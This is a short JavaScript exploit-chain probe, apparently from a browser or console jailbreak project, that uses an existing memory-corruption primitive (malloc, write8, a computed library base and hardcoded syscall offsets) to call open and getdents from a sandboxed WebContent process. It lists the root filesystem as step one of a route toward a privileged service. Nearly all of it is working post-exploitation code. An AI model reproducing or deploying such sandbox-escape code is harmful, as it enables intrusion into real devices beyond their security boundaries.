// probe170 — enumerate the readable filesystem root from WebContent.
//
// Page-cache route step 1: we need the readable app-tree inventory and which
// config/registry/asset a privileged service consumes.  The app data dir name
// is randomized per boot, so list "/" first.
//
// open("/", O_RDONLY|O_DIRECTORY, 0) returns the lowest free fd (5, as
// blockpool_open did).  getdents(fd, buf, 0x800) then fills buf.  The fd is
// brute-forced over 5..8; the valid one returns the entries, the others fail
// harmlessly.  POC_RESULT shows the getdents counts; POC_OUT dumps the buffer.
const P170_BUF = 0x800;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;

  const OPEN = S(0x1bed0);     // 5
  const CLOSE = S(0x1c500);    // 6
  const GETDENTS = S(0x1d550); // 272

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const path = m(2);
  write8(path + 0, 0x2f); // "/"
  write8(path + 1, 0);
  const buf = m(P170_BUF);

  const calls = [];
  calls.push({ address: OPEN, args: [path, 0x20000, 0], tag: 'open' });
  for (let fd = 5; fd <= 8; fd++) {
    calls.push({
      address: GETDENTS,
      args: [fd, buf, P170_BUF],
      tag: 'gd' + fd,
    });
  }
  calls.push({ address: b + OFFSETS.lk_errno, args: [], tag: 'errno' });

  const outputs = [];
  for (let off = 0; off < 0x100; off += 0x40)
    outputs.push({ tag: 'dir' + off.toString(16), addr: buf + off, length: 64 });
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
